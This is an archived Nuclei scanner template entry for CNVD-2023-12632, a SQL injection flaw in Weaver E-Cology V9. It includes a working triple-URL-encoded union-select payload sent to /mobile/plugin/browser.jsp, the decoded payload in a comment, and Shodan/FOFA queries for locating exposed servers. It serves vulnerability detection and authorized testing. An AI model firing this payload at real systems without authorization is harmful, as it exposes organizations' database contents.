---
title: 'CNVD-2023-12632: E-Cology V9 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: E-Cology V9
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-12632.yaml
biupoc_url: https://poc.biu.life/ti/TzdefiFsLjLtUM_o901LVkxXPv0oAsE_SbzCakJIsJVaGjSSK73762g6EOZ_bYO80BYfkm0gK4m97U-EShoJ9ieYu5w
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-12632
- https://vulners.com/cnvd/CNVD-2023-12632
- https://s4e.io/tools/e-cology-v9-sql-injection-cnvd-2023-12632
- https://github.com/Only-MrLi/POC/blob/main/%E6%B3%9B%E5%BE%AEe-cology9_SQL%E6%B3%A8%E5%85%A5-CNVD-2023-12632.md
- https://cn-sec.com/archives/1710341.html
- https://blog.csdn.net/Trouble_99/article/details/129639082
- https://github.com/SharpKean/CNVD-2023-12632_POC
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
- https://cybersecurityasia.net/cloudsek-unveils-new-androxgh0st-findings/
---

# CNVD-2023-12632: E-Cology V9 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TzdefiFsLjLtUM_o901LVkxXPv0oAsE_SbzCakJIsJVaGjSSK73762g6EOZ_bYO80BYfkm0gK4m97U-EShoJ9ieYu5w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：E-Cology V9
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology9 is a new and efficient collaborative office system created by Panmicro for medium and large organizations. There is a SQL injection vulnerability in Panmicro ecology9, which can be exploited by attackers to obtain sensitive database information.

## PoC

```yaml
id: CNVD-2023-12632

info:
  name: E-Cology V9 - SQL Injection
  author: daffainfo
  severity: high
  description: |
    Ecology9 is a new and efficient collaborative office system created by Panmicro for medium and large organizations. There is a SQL injection vulnerability in Panmicro ecology9, which can be exploited by attackers to obtain sensitive database information.
  reference:
    - https://www.zhihu.com/tardis/zm/art/625931869?source_id=1003
    - https://blog.csdn.net/qq_50854662/article/details/129992329
  metadata:
    verified: true
    max-request: 1
    shodan-query: 'ecology_JSessionid'
    fofa-query: app="泛微-协同商务系统"
  tags: cnvd,cnvd2023,ecology,sqli,vuln

# a' union select 1,''+(SELECT md5(9999999))+'
# URL encoded 3 times
http:
  - raw:
      - |
        POST /mobile/plugin/browser.jsp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        isDis=1&browserTypeId=269&keyword=%25%32%35%25%33%36%25%33%31%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%35%25%32%35%25%33%36%25%36%35%25%32%35%25%33%36%25%33%39%25%32%35%25%33%36%25%36%36%25%32%35%25%33%36%25%36%35%25%32%35%25%33%32%25%33%30%25%32%35%25%33%37%25%33%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%36%33%25%32%35%25%33%36%25%33%35%25%32%35%25%33%36%25%33%33%25%32%35%25%33%37%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%33%25%33%31%25%32%35%25%33%32%25%36%33%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%33%37%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%38%25%32%35%25%33%35%25%33%33%25%32%35%25%33%34%25%33%35%25%32%35%25%33%34%25%36%33%25%32%35%25%33%34%25%33%35%25%32%35%25%33%34%25%33%33%25%32%35%25%33%35%25%33%34%25%32%35%25%33%32%25%33%30%25%32%35%25%33%36%25%36%34%25%32%35%25%33%36%25%33%34%25%32%35%25%33%33%25%33%35%25%32%35%25%33%32%25%33%38%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%33%25%33%39%25%32%35%25%33%32%25%33%39%25%32%35%25%33%32%25%33%39%25%32%35%25%33%32%25%36%32%25%32%35%25%33%32%25%33%37

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '283f42764da6dba2522412916b031080'
          - '"autoCount"'
          - '"autoGet"'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220460bfc72db3f15271177e24c7f7dd8b05a1582f119f78aec1c8571995e06ec760220775db6a5743c58f8f9cd1445bbe8803819182017bf4b0b09b0297c50f8cf032b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2023-12632-e-cology-v9-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2023-12632-e-cology-v9-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-12632.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-12632
- https://vulners.com/cnvd/CNVD-2023-12632
- https://s4e.io/tools/e-cology-v9-sql-injection-cnvd-2023-12632
- https://github.com/Only-MrLi/POC/blob/main/%E6%B3%9B%E5%BE%AEe-cology9_SQL%E6%B3%A8%E5%85%A5-CNVD-2023-12632.md
- https://cn-sec.com/archives/1710341.html
- https://blog.csdn.net/Trouble_99/article/details/129639082
- https://github.com/SharpKean/CNVD-2023-12632_POC
- https://www.cloudsek.com/blog/mozi-resurfaces-as-androxgh0st-botnet-unraveling-the-latest-exploitation-wave
- https://cybersecurityasia.net/cloudsek-unveils-new-androxgh0st-findings/
